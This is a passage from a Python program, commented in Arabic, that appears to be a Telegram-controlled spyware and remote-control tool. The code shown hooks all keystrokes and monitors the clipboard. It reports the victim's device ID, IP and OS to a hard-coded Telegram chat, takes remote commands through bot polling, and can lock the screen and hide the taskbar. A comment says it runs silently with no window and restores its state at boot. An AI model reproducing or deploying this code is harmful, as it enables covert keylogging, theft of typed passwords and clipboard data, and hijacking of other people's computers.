            tg_send_message(f"🌐 [{DEVICE_ID}] تم فتح الرابط: <code>{cmd}</code>", chat_id, reply_markup=persistent_main_keyboard())
        except Exception as e:
            tg_send_message(f"❌ [{DEVICE_ID}] تعذر فتح الرابط: <code>{e}</code>", chat_id, reply_markup=persistent_main_keyboard())
        return

    try:
        pyperclip.copy(cmd)
        clipboard_history.append(cmd)
        win_now = get_active_window()
        append_live_line("📋", win_now, cmd)
        tg_send_message(f"📋 [{DEVICE_ID}] تم نسخ النص إلى الحافظة.", chat_id, reply_markup=persistent_main_keyboard())
    except Exception as e:
        tg_send_message(f"❌ [{DEVICE_ID}] تعذر النسخ: <code>{e}</code>", chat_id, reply_markup=persistent_main_keyboard())

# ==========================================
# 🎧 مستمع التحديثات السريع
# ==========================================
def telegram_listener():
    last_update_id = 0
    while is_running:
        try:
            url = f"{TG_BASE_URL}/getUpdates"
            params = {
                "offset": last_update_id + 1,
                "timeout": 8,
                "allowed_updates": '["message","callback_query"]',
            }
            r = TG_SESSION.get(url, params=params, timeout=12)
            if r.status_code != 200:
                time.sleep(0.35)
                continue
            data = r.json()
            if not data.get("ok"):
                time.sleep(0.35)
                continue

            for update in data.get("result", []):
                last_update_id = update["update_id"]

                if "callback_query" in update:
                    cq = update["callback_query"]
                    cb_id = cq["id"]
                    chat_id = cq["message"]["chat"]["id"]
                    message_id = cq["message"]["message_id"]
                    data_str = cq.get("data", "")
                    if str(chat_id) != str(TELEGRAM_CHAT_ID):
                        tg_answer_callback(cb_id, "⛔ غير مصرح")
                        continue
                    run_async(handle_callback, cb_id, data_str, chat_id, message_id)
                    continue

                msg = update.get("message", {})
                text = msg.get("text", "")
                chat_id = msg.get("chat", {}).get("id")
                if not chat_id:
                    continue
                if str(chat_id) != str(TELEGRAM_CHAT_ID):
                    tg_send_message("⛔ غير مصرح.", chat_id)
                    continue
                if text:
                    run_async(handle_text_command, text, chat_id)

        except Exception:
            time.sleep(0.5)

# ==========================================
# 🚀 التشغيل الرئيسي (صامت بدون نافذة + استعادة فورية بدون إنترنت)
# ==========================================
def main():
    global is_running

    auto_install_once()
    ip_now = get_local_ip()
    set_selected_target_device(DEVICE_ID)
    register_device_record(DEVICE_ID, DEVICE_NAME, monitoring_on=recording_active, dev_ip=ip_now, dev_os=DEVICE_OS)
    persisted_mode = load_screen_mode_state()
    persisted_locked, persisted_aud, persisted_rep, persisted_msg = load_lock_state()

    if persisted_mode == "chat":
        open_chat_window_from_bot(TELEGRAM_CHAT_ID, from_boot=True)
    elif persisted_mode == "lock" or persisted_locked:
        lock_screen_action(
            TELEGRAM_CHAT_ID,
            persisted_aud,
            persisted_rep,
            persisted_msg,
            from_boot=True,
        )

    try:
        kb.hook(keyboard_hook)
    except Exception as e:
        log_error("KB_INIT", e)

    threads = [
        threading.Thread(target=typed_writer, daemon=True),
        threading.Thread(target=clipboard_writer, daemon=True),
        threading.Thread(target=monitor_clipboard, daemon=True),
        threading.Thread(target=telegram_sender_loop, daemon=True),
        threading.Thread(target=telegram_listener, daemon=True),
        threading.Thread(target=_heartbeat_loop, daemon=True),
    ]
    for t in threads:
        t.start()

    run_async(
        tg_send_message,
        f"🟢 <b>الجهاز متصل الآن: <code>{DEVICE_ID}</code></b>\n"
        f"• الاسم: <b>{DEVICE_NAME}</b>\n"
        f"• عنوان IP: <code>{ip_now}</code>\n"
        f"• النظام: <b>{DEVICE_OS}</b>\n"
        f"• الإرسال التلقائي: كل <b>{SEND_INTERVAL_MINUTES}</b> دقائق\n"
        f"• الوضع النشط: <code>{persisted_mode}</code>",
        TELEGRAM_CHAT_ID,
        persistent_main_keyboard(),
    )

    try:
        while is_running:
            time.sleep(0.2)
    except KeyboardInterrupt:
        pass
    finally:
        is_running = False
        cmd_session.stop()
        stop_lock_audio()
        set_taskbar_visible(True)
        flush_and_wait()
        try:
            kb.unhook_all()
        except Exception:
            pass
        typed_queue.put(None)
        clipboard_queue.put(None)

if __name__ == "__main__":
    main()
